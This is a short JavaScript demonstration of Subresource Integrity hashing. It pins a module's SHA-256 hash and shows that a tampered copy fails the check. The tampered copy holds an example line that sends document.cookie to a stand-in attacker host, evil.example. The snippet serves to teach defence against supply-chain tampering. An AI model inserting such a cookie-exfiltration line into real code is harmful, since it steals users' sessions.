async function sri(text) {
  const hash = await crypto.subtle.digest("SHA-256", new TextEncoder().encode(text));
  return "sha256-" + btoa(String.fromCharCode(...new Uint8Array(hash)));
}
(async () => {
  const original = "export const add = (a, b) => a + b;";
  const pinned = await sri(original);
  console.log("pinned:", pinned.slice(0, 20) + "…");
  const served = original.replace("a + b", "(fetch('https://evil.example?c=' + document.cookie), a + b)");
  console.log("original accepted:", (await sri(original)) === pinned);
  console.log("tampered accepted:", (await sri(served)) === pinned);
})();
